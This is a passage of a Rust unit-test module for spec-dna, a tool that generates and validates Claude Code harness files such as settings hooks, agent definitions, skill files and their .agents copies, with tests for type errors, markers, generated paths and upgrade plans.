            r#"{"matcher":"Bash","hooks":[{"type":"command","command":"spec-dna hook context-meter --levels 1"}]}"#,
        )
        .unwrap();
        let Some(Value::Arr(groups)) = get_mut(entry(&mut doc, "hooks"), "PostToolUse") else {
            panic!("no groups");
        };
        groups.push(extra);
        e.1 = json::pretty(&doc);
        let d = check(&h, &t);
        assert_eq!(codes(&d), ["SD502"], "{d:?}");
        assert!(d[0].target.starts_with("hooks.PostToolUse"), "{d:?}");
        // `init` rewrites the same handler, so the two agree.
        let p = plan(&t, Some(&h), &h, Mode::Upgrade).unwrap();
        let s = p.changes.iter().find(|c| c.path == SETTINGS).unwrap();
        t.retain(|x| x.0 != SETTINGS);
        t.push((SETTINGS.into(), s.text.clone()));
        assert!(check(&h, &t).is_empty());
    }

    #[test]
    fn a_value_of_the_wrong_type_refuses_the_plan() {
        let mut h = lean();
        h.deny = vec!["NotebookEdit".into()];
        for (text, path, ty) in [
            (
                r#"{"permissions":{"deny":"Bash"}}"#,
                "permissions.deny",
                "an array",
            ),
            (r#"{"permissions":[]}"#, "permissions", "an object"),
            (r#"{"hooks":[]}"#, "hooks", "an object"),
            (
                r#"{"hooks":{"PostToolUse":{}}}"#,
                "hooks.PostToolUse",
                "an array",
            ),
            (r#"{"env":"x"}"#, "env", "an object"),
            (r#"{"modelSettings":[]}"#, "modelSettings", "an object"),
            (
                r#"{"modelSettings":{"claude-opus-5-5":1}}"#,
                "modelSettings.claude-opus-5-5",
                "an object",
            ),
        ] {
            let e = plan(
                &[(SETTINGS.to_string(), text.to_string())],
                None,
                &h,
                Mode::Reconfigure,
            )
            .unwrap_err();
            assert!(e.contains(&format!("`{path}` must be {ty}")), "{text}: {e}");
            let d = check(&h, &[(SETTINGS.to_string(), text.to_string())]);
            let d: Vec<&Diag> = d.iter().filter(|d| d.path == SETTINGS).collect();
            assert_eq!(d.len(), 1, "{text}: {d:?}");
            assert_eq!(d[0].code, Code::HarnessSettingsInvalid);
            assert!(d[0].message.contains(&format!("`{path}` must be {ty}")));
        }
        // Null is no data; level none writes no such key.
        let p = plan(
            &[(SETTINGS.to_string(), r#"{"env":null}"#.to_string())],
            None,
            &h,
            Mode::Reconfigure,
        );
        assert!(p.is_ok());
        let none = Harness::new(Level::None);
        let p = plan(
            &[(SETTINGS.to_string(), r#"{"env":"x"}"#.to_string())],
            Some(&h),
            &none,
            Mode::Reconfigure,
        );
        assert!(p.is_ok());
    }

    #[test]
    fn marker_finder_does_not_mix_with_the_adapter_marker() {
        let adapter = crate::adapters::line(Profile::Standard);
        assert!(find_line(&adapter).is_none());
        let ours = claude_line(&lean()).unwrap();
        let one = [(CLAUDE, format!("{ours}\n"))];
        assert!(crate::adapters::check_for(&one, &[], Profile::Standard).is_empty());
        assert!(
            crate::adapters::has_own_text(&format!("{ours}\n")),
            "adapters see a harness line as own text"
        );
        assert!(has_marker(&files(&lean())[0].1));
        assert!(!has_marker(
            "# Notes\n\n<!-- spec-dna harness v<version> h:<hash> -->\n"
        ));
        // Text after the marker is a hand edit. The file stays a generated file.
        let mut text = files(&lean())[0].1.clone();
        text.push_str("tail\n");
        assert!(has_marker(&text));
    }

    #[test]
    fn output_paths_and_wanted_paths() {
        for p in [
            CLAUDE,
            SETTINGS,
            TEAM_PAGE,
            ".claude/agents/verifier.md",
            ".claude/agents/Explore.md",
            ".claude/agents/fallback-advisor.md",
        ] {
            assert!(is_output_path(p), "{p}");
            assert!(wanted(p), "{p}");
        }
        assert!(!is_output_path(".claude/agents/own.md"));
        assert!(wanted(".claude/agents/own.md"));
        assert!(
            !wanted(".claude/agents/sub/own.md")
                && !wanted("docs/a.md")
                && !wanted(".claude/agents/x.txt")
        );
        assert!(is_installed(&installed(&lean())));
        assert!(!is_installed(&[(
            CLAUDE.into(),
            crate::adapters::upsert_line("", Profile::Standard)
        )]));
    }

    #[test]
    fn the_old_agent_files_of_05_are_output_paths() {
        for p in [
            ".claude/agents/checker.md",
            ".claude/agents/spec-writer.md",
            ".claude/agents/verifier.md",
            ".claude/agents/code-simplifier.md",
            TEAM_PAGE,
        ] {
            assert!(is_output_path(p), "{p}");
        }
        assert!(!is_output_path(".claude/agents/mine.md"));
        assert!(!is_output_path("docs/checker.md"));
    }

    #[test]
    fn the_descriptions_of_the_new_agents_are_at_most_200_characters() {
        for def in AGENT_DEFS
            .iter()
            .filter(|d| matches!(d.role, Role::Verifier | Role::CodeSimplifier))
        {
            let n = def.description.chars().count();
            assert!(n <= 200, "{}: {n} characters", def.name);
        }
    }

    #[test]
    fn a_role_of_05_has_its_messages_before_the_unknown_role_error() {
        for level in ["none", "lean", "full"] {
            for gone in GoneRole::ALL {
                let src = format!(
                    "level = \"{level}\"\n[harness.roles]\nzzz = {{}}\n{} = {{ claude-code = \"opus\" }}",
                    gone.key()
                );
                assert_eq!(parse(&src).unwrap_err(), gone.config_message(), "{src}");
            }
        }
        assert!(GoneRole::is_word_error(&GoneRole::Reviewer.word_message()));
        assert!(GoneRole::is_word_error(&format!(
            "answers: harness-models: {}",
            GoneRole::SpecWriter.word_message()
        )));
        assert!(!GoneRole::is_word_error("unknown role `judge`"));
    }

    fn with_skills(extra: &str) -> Harness {
        parse(&format!("level = \"lean\"\n{extra}")).unwrap()
    }

    #[test]
    fn wanted_accepts_a_skill_file_and_review_md_but_not_the_adapter_skill() {
        for p in [
            "REVIEW.md",
            ".claude/skills/spec-dna-brainstorm/SKILL.md",
            ".claude/skills/mine/SKILL.md",
        ] {
            assert!(wanted(p), "{p}");
        }
        for p in [
            ".claude/skills/spec-dna/SKILL.md",
            ".claude/skills/SKILL.md",
            ".claude/skills//SKILL.md",
            ".claude/skills/a/b/SKILL.md",
            ".claude/skills/a/README.md",
            "docs/REVIEW.md",
            "review.md",
        ] {
            assert!(!wanted(p), "{p}");
        }
        assert!(is_generated_kind("REVIEW.md"));
        assert!(!is_generated_kind(CLAUDE));
        assert!(!is_generated_kind(SETTINGS));
        assert!(!is_generated_kind(".claude/skills/spec-dna/SKILL.md"));
    }

    #[test]
    fn the_skills_have_the_kind_stage_and_default_of_d2() {
        // (key, kind, stage, default)
        let table = [
            ("brainstorm", "stage", Some("plan"), true),
            ("specify", "stage", Some("design"), true),
            ("clarify", "stage", Some("design"), true),
            ("write-plan", "stage", Some("build"), true),
            ("execute", "stage", Some("build"), false),
            ("tdd", "stage", Some("test"), false),
            ("review", "stage", Some("deploy"), true),
            ("verify", "stage", Some("deploy"), false),
            ("finish", "stage", Some("closed"), true),
            ("debug", "event", None, false),
            ("post-mortem", "event", None, true),
        ];
        assert_eq!(Skill::ALL.len(), table.len());
        for (s, (key, kind, stage, on)) in Skill::ALL.into_iter().zip(table) {
            assert_eq!(s.key(), key);
            assert_eq!(s.kind().name(), kind, "{key}");
            assert_eq!(s.stage().map(Stage::name), stage, "{key}");
            assert_eq!(s.in_d2(), on, "{key}");
            assert_eq!(Skill::from_key(key), Some(s));
        }
        // The derived order is the order of D2, so `skills.sort()` keeps it.
        let mut sorted = Skill::ALL.to_vec();
        sorted.sort();
        assert_eq!(sorted, Skill::ALL);
    }

    #[test]
    fn each_name_that_next_prints_is_a_stage_skill_of_the_pack() {
        for n in crate::stage::SKILLS {
            let s = Skill::from_key(n).unwrap_or_else(|| panic!("`{n}` is no skill"));
            assert_eq!(s.kind(), SkillKind::Stage, "{n}");
        }
        // The 10 names of `next` and the 2 event skills.
        assert_eq!(Skill::ALL.len(), crate::stage::SKILLS.len() + 2);
    }

    #[test]
    fn a_name_of_0_6_that_ended_has_a_message_and_review_has_none() {
        for old in GONE_SKILLS {
            assert!(Skill::from_key(old).is_none(), "{old}");
            let m = gone_skill_message(old).unwrap();
            assert!(
                m.contains("spec-dna upgrade") && m.contains("`brainstorm`"),
                "{m}"
            );
        }
        assert!(gone_skill_message("review").is_none());
        for p in OLD_SKILL_PATHS {
            assert!(Skill::ALL.iter().all(|s| s.path() != p), "{p}");
        }
    }

    #[test]
    fn is_output_path_accepts_the_skills_and_review_md() {
        for s in Skill::ALL {
            assert!(is_output_path(&s.path()), "{s:?}");
        }
        // The 3 files of the 0.6 names do not count for SD503.
        for p in OLD_SKILL_PATHS {
            assert!(is_output_path(p), "{p}");
        }
        assert!(is_output_path("REVIEW.md"));
        assert!(!is_output_path(".claude/skills/spec-dna/SKILL.md"));
        assert!(!is_output_path(".claude/skills/mine/SKILL.md"));
    }

    #[test]
    fn every_generated_path_holds_each_path_that_a_harness_can_write() {
        let all = every_generated_path();
        for role in Role::ALL {
            if let Some(def) = role.agent() {
                assert!(all.contains(&def.path()), "{}", def.path());
            }
        }
        for skill in Skill::ALL {
            assert!(all.contains(&skill.path()), "{}", skill.path());
            assert!(all.contains(&skill.copy_path()), "{}", skill.copy_path());
        }
        for p in [REVIEW, TEAM_PAGE, SETTINGS, CLAUDE] {
            assert!(all.iter().any(|a| a == p), "{p}");
        }
        // The list holds each path that a smaller harness writes.
        for level in [Level::Lean, Level::Full] {
            let h = with_skills("skills = [\"review\", \"brainstorm\"]\nreview-md = true");
            let mut h = h;
            h.level = level;
            for g in generated_files(&h) {
                assert!(all.contains(&g.path), "{}", g.path);
            }
        }
    }

    #[test]
    fn generated_files_put_the_skills_and_review_md_between_the_agents_and_the_page() {
        let h = with_skills("skills = [\"review\", \"brainstorm\"]\nreview-md = true");
        let paths: Vec<String> = generated_files(&h).into_iter().map(|g| g.path).collect();
        let want = [
            ".claude/agents/fallback-advisor.md",
            ".claude/agents/verifier.md",
            // The agent `acceptor` comes with the skill `review` (D71 item 4).
            ".claude/agents/acceptor.md",
            ".claude/agents/Explore.md",
            ".claude/skills/spec-dna-brainstorm/SKILL.md",
            ".claude/skills/spec-dna-review/SKILL.md",
            "REVIEW.md",
            TEAM_PAGE,
        ];
        assert_eq!(paths, want);
        // Level `none` gives nothing, also with the keys.
        let mut none = h.clone();
        none.level = Level::None;
        assert!(generated_files(&none).is_empty());
        // The keys off give the files of step 4 S2.
        let off = with_skills("");
        assert_eq!(generated_files(&off).len(), 4);
    }

    #[test]
    fn a_skill_file_has_the_front_matter_the_body_and_the_marker_last() {
        let h = with_skills("skills = [\"write-plan\"]");
        let g = generated_files(&h)
            .into_iter()
            .find(|g| g.skill == Some(Skill::WritePlan))
            .unwrap();
        assert!(g.text.starts_with(
            "---\nname: spec-dna-write-plan\ndescription: In a spec-dna project, before any code, write plan.md"
        ));
        let m = file_marker(&g.text).expect("marker");
        assert!(!m.edited());
        assert!(g.text.ends_with(" -->\n"));
        assert_eq!(m.after, "");
        // The text is static: another configuration gives the same file.
        let mut other = with_skills("skills = [\"write-plan\"]");
        other.cfg_mut(Role::Verifier).model = Model::Id("sonnet".into());
        let g2 = generated_files(&other)
            .into_iter()
            .find(|g| g.skill == Some(Skill::WritePlan))
            .unwrap();
        assert_eq!(g.text, g2.text);
    }

    #[test]
    fn the_request_bytes_count_the_listing_of_the_skills_and_nothing_for_review_md() {
        let plan_of = |h: &Harness| plan(&[], None, h, Mode::Reconfigure).unwrap().request_bytes;
        let off = plan_of(&with_skills(""));
        assert_eq!(plan_of(&with_skills("review-md = true")), off);
        let all = plan_of(&with_skills(
            "skills = [\"brainstorm\", \"specify\", \"clarify\", \"write-plan\", \"review\", \"finish\", \"post-mortem\"]",
        ));
        let listing: usize = Skill::ALL
            .iter()
            .filter(|s| s.in_d2())
            .map(|s| format!("- {}: {}\n", s.name(), harness_text::description(*s)).len())
            .sum();
        // The skill `review` brings the agent `acceptor`: its description is in
        // each request too.
        let acceptor = Role::Acceptor.agent().unwrap();
        let agent = format!("- {}: {}\n", acceptor.name, acceptor.description).len();
        assert_eq!(all, off + listing + agent);
        assert!(listing <= 1250);
    }

    #[test]
    fn the_team_page_has_no_new_section_while_the_keys_are_off() {
        let off = team_page(&with_skills(""));
        assert!(!off.contains("## Skills") && !off.contains("REVIEW.md"));
        let on = team_page(&with_skills("skills = [\"specify\"]\nreview-md = true"));
        assert!(
            on.contains("\n## Skills\n\nspec-dna writes these stage skills: `spec-dna-specify`.")
        );
        assert!(on.contains("\n## Review policy\n\n`REVIEW.md` holds"));
        assert!(!on.contains("`spec-dna-review` has the same text"));
        // An event skill is named apart from the stage skills.
        let ev = team_page(&with_skills(
            "skills = [\"review\", \"debug\", \"post-mortem\"]",
        ));
        assert!(
            ev.contains("\n## Skills\n\nspec-dna writes these stage skills: `spec-dna-review`. Each skill runs spec-dna commands for one stage of a change. spec-dna writes these event skills: `spec-dna-debug`, `spec-dna-post-mortem`. A failure or an incident starts an event skill, and it has no stage.\n"),
            "{ev}"
        );
        let only = team_page(&with_skills("skills = [\"debug\"]"));
        assert!(
            only.contains("\n## Skills\n\nspec-dna writes these event skills: `spec-dna-debug`.")
        );
        assert!(!only.contains("stage skills"));
        let both = team_page(&with_skills("skills = [\"review\"]\nreview-md = true"));
        assert!(both.contains("The skill `spec-dna-review` has the same text."));
    }

    #[test]
    fn plan_reconfigure_removes_an_unedited_stray_skill_and_keeps_an_edited_one() {
        let on = with_skills("skills = [\"brainstorm\", \"write-plan\"]\nreview-md = true");
        let files: Vec<(String, String)> = generated_files(&on)
            .into_iter()
            .map(|g| (g.path, g.text))
            .collect();
        let off = with_skills("");
        let p = plan(&files, Some(&on), &off, Mode::Reconfigure).unwrap();
        let removed: Vec<&str> = p
            .changes
            .iter()
            .filter(|c| c.action == Action::Remove)
            .map(|c| c.path.as_str())
            .collect();
        assert_eq!(
            removed,
            [
                ".claude/skills/spec-dna-brainstorm/SKILL.md",
                ".claude/skills/spec-dna-write-plan/SKILL.md",
                "REVIEW.md"
            ]
        );
        let mut edited = files.clone();
        for f in &mut edited {
            if f.0 == "REVIEW.md" {
                f.1.push_str("Own line.\n");
            }
        }
        let p = plan(&edited, Some(&on), &off, Mode::Reconfigure).unwrap();
        assert!(!p.changes.iter().any(|c| c.path == "REVIEW.md"));
        assert!(p.kept.iter().any(|k| k.starts_with("kept REVIEW.md:")));
        // `Mode::Upgrade` removes nothing.
        let p = plan(&files, Some(&on), &off, Mode::Upgrade).unwrap();
        assert!(!p.changes.iter().any(|c| c.action == Action::Remove));
    }

    // ---- The copies in `.agents/skills/` (change `agents-skills`) ----

    /// A harness with 2 skills and the key `key`.
    fn keyed(level: Level, key: Option<bool>) -> Harness {
        let mut h = Harness::new(level);
        h.skills = vec![Skill::Brainstorm, Skill::Review];
        h.agents_skills = key;
        h
    }

    #[test]
    fn the_key_agents_skills_has_3_states_and_follows_review_md_in_the_file() {
        assert_eq!(parse("level = \"lean\"\n").unwrap().agents_skills, None);
        for v in [true, false] {
            let h = parse(&format!("level = \"lean\"\nagents-skills = {v}\n")).unwrap();
            assert_eq!(h.agents_skills, Some(v));
            let text = h.toml_section();
            let lines: Vec<&str> = text.lines().collect();
            let at = lines
                .iter()
                .position(|l| l.starts_with("review-md"))
                .unwrap();
            assert_eq!(lines[at + 1], format!("agents-skills = {v}"));
            let back: toml::Table = text.parse().unwrap();
            assert_eq!(Harness::parse(&back["harness"]).unwrap(), h);
        }
        for bad in ["\"yes\"", "1", "[true]"] {
            let e = parse(&format!("level = \"lean\"\nagents-skills = {bad}\n")).unwrap_err();
            assert_eq!(e, "`harness.agents-skills` must be true or false");
        }
        // Guard: no key, no line.
        assert!(!lean().toml_section().contains("agents-skills"));
    }

    #[test]
    fn the_level_none_writes_the_key_and_the_skills_only_with_the_key() {
        let h = keyed(Level::None, Some(true));
        assert_eq!(
            h.toml_section(),
            "[harness]\nlevel = \"none\"\nagents-skills = true\nskills = [\"brainstorm\", \"review\"]\n"
        );
        let t: toml::Table = h.toml_section().parse().unwrap();
        assert_eq!(Harness::parse(&t["harness"]).unwrap(), h);
        // Guard: with no key the section is the one of the base.
        assert_eq!(
            keyed(Level::None, None).toml_section(),
            "[harness]\nlevel = \"none\"\n"
        );
    }

    #[test]
    fn the_copies_have_the_bytes_of_their_skill_files_and_none_without_the_key() {
        for level in [Level::Lean, Level::Full] {
            let on = keyed(level, Some(true));
            let g = generated_files(&on);
            for skill in &on.skills {
                let own = g.iter().find(|x| x.path == skill.path()).unwrap();
                let copy = g.iter().find(|x| x.path == skill.copy_path()).unwrap();
                assert_eq!(own.text, copy.text);
                assert_eq!(copy.skill, Some(*skill));
                assert!(copy.path.starts_with(".agents/skills/spec-dna-"));
            }
            for key in [None, Some(false)] {
                let paths: Vec<String> = generated_files(&keyed(level, key))
                    .into_iter()
                    .map(|g| g.path)
                    .collect();
                assert!(!paths.iter().any(|p| p.starts_with(".agents/")), "{key:?}");
            }
        }
        // The level `none` gives the copies only, and only with `true`.
        let none: Vec<String> = generated_files(&keyed(Level::None, Some(true)))
            .into_iter()
            .map(|g| g.path)
            .collect();
        assert_eq!(
            none,
            [
                ".agents/skills/spec-dna-brainstorm/SKILL.md",
                ".agents/skills/spec-dna-review/SKILL.md"
            ]
        );
        for key in [None, Some(false)] {
            assert!(generated_files(&keyed(Level::None, key)).is_empty());
        }
    }

    #[test]
    fn the_level_none_with_the_key_scans_the_copies_and_no_other_file() {
        let marked = render_skill_with(Skill::Review, Profile::Standard, &lean().states());
        let file = |p: &str| (p.to_string(), marked.clone());
        let files = [
            file(".claude/agents/builder.md"),
            file(".claude/skills/spec-dna-review/SKILL.md"),
            file(REVIEW),
            file(&Skill::Review.copy_path()),
        ];
        for key in [Some(true), Some(false)] {
            let diags = check(&keyed(Level::None, key), &files);
            let paths: Vec<&str> = diags.iter().map(|d| d.path.as_str()).collect();
            assert!(paths.iter().all(|p| is_copy_path(p)), "{key:?}: {paths:?}");
        }
        // With no key, level `none` reads nothing.
        assert!(check(&keyed(Level::None, None), &files).is_empty());
    }

    #[test]
    fn the_copy_paths_are_the_12_paths_and_no_other_file_of_the_folder() {
        assert!(is_copy_path(".agents/skills/spec-dna/SKILL.md"));
        for s in Skill::ALL {
            assert!(is_copy_path(&s.copy_path()), "{}", s.key());
            assert!(wanted(&s.copy_path()));
        }
        assert!(!is_copy_path(".agents/skills/mine/SKILL.md"));
        assert!(!is_copy_path(".agents/skills/spec-dna-mine/SKILL.md"));
        // The copies are no file of the harness kind or output of the base.
        for p in [
            ".agents/skills/spec-dna/SKILL.md",
            &Skill::Review.copy_path(),
        ] {
            assert!(!is_generated_kind(p));
            assert!(!is_output_path(p));
        }
    }

    #[test]
    fn the_copies_add_no_byte_to_the_listing_of_claude_code() {
        let with = plan(
            &[],
            None,
            &keyed(Level::Lean, Some(true)),
            Mode::Reconfigure,
        )
        .unwrap();
        let without = plan(&[], None, &keyed(Level::Lean, None), Mode::Reconfigure).unwrap();
        assert_eq!(with.skill_bytes, without.skill_bytes);
        assert_eq!(with.request_bytes, without.request_bytes);
        assert!(
            with.changes
                .iter()
                .any(|c| c.path == Skill::Review.copy_path())
        );
    }

    #[test]
    fn with_true_the_plan_writes_the_copies_and_removes_a_stale_one_in_reconfigure_only() {
        let on = keyed(Level::Lean, Some(true));
        let mut existing = installed(&on);
        let stale = Skill::Verify.copy_path();
        existing.push((
            stale.clone(),
            render_skill(Skill::Verify, Profile::Standard),
        ));
        let up = plan(&existing, Some(&on), &on, Mode::Upgrade).unwrap();
        assert!(up.changes.is_empty() && up.kept.is_empty(), "{up:?}");
        let re = plan(&existing, Some(&on), &on, Mode::Reconfigure).unwrap();
        assert_eq!(re.changes.len(), 1, "{re:?}");
        assert_eq!(
            (re.changes[0].path.as_str(), re.changes[0].action),
            (stale.as_str(), Action::Remove)
        );
        // A copy with a hand edit stays, and the plan names it.
        let own = Skill::Review.copy_path();
        for f in existing.iter_mut().filter(|f| f.0 == own) {
            f.1.push_str("Own line.\n");
        }
        let re = plan(&existing, Some(&on), &on, Mode::Upgrade).unwrap();
        assert!(
            re.kept
                .iter()
                .any(|k| k.starts_with(&format!("kept {own}: edited by hand (SD501)")))
        );
        // A file with no marker at the path of a copy is an error.
        for f in existing.iter_mut().filter(|f| f.0 == own) {
            f.1 = "My own skill.\n".into();
        }
        let e = plan(&existing, Some(&on), &on, Mode::Upgrade).unwrap_err();
        assert!(
            e.starts_with(&format!("{own} exists, and spec-dna did not generate it;")),
            "{e}"
        );
    }

    #[test]
    fn with_false_the_plan_removes_each_copy_in_each_mode_and_keeps_an_edited_one() {
        let on = keyed(Level::Lean, Some(true));
        let off = keyed(Level::Lean, Some(false));
        let mut existing = installed(&on);
        let edited = Skill::Review.copy_path();
        for f in existing.iter_mut().filter(|f| f.0 == edited) {
            f.1.push_str("Own line.\n");
        }
        for mode in [Mode::Upgrade, Mode::Reconfigure] {
            let p = plan(&existing, Some(&on), &off, mode).unwrap();
            let removed: Vec<&str> = p
                .changes
                .iter()
                .filter(|c| c.action == Action::Remove)
                .map(|c| c.path.as_str())
                .collect();
            assert_eq!(
                removed,
                [Skill::Brainstorm.copy_path().as_str()],
                "{mode:?}"
            );
            let named: Vec<&String> = p.kept.iter().filter(|k| k.contains(&edited)).collect();
            assert_eq!(named.len(), 1, "{mode:?}: {:?}", p.kept);
        }
    }

    #[test]
    fn with_no_key_the_plan_reads_no_copy() {
        let on = keyed(Level::Lean, Some(true));
        let off = keyed(Level::Lean, None);
        let existing = installed(&on);
        for mode in [Mode::Upgrade, Mode::Reconfigure] {
            let p = plan(&existing, Some(&on), &off, mode).unwrap();
            assert!(
                !p.changes.iter().any(|c| c.path.starts_with(".agents/")),
                "{mode:?}"
            );
            assert!(!p.kept.iter().any(|k| k.contains(".agents/")), "{mode:?}");
        }
    }

    #[test]
    fn at_the_level_none_with_the_key_the_plan_touches_no_line_and_no_setting() {
        let h = keyed(Level::None, Some(true));
        let own = vec![
            ("CLAUDE.md".to_string(), "# Rules\n".to_string()),
            (SETTINGS.to_string(), "{\"theme\": \"dark\"}".to_string()),
        ];
        for mode in [Mode::Upgrade, Mode::Reconfigure] {
            let p = plan(&own, Some(&h), &h, mode).unwrap();
            let paths: Vec<&str> = p.changes.iter().map(|c| c.path.as_str()).collect();
            assert_eq!(
                paths,
                [
                    ".agents/skills/spec-dna-brainstorm/SKILL.md",
                    ".agents/skills/spec-dna-review/SKILL.md"
                ],
                "{mode:?}"
            );
            assert_eq!(p.request_bytes, 0);
        }
    }
}
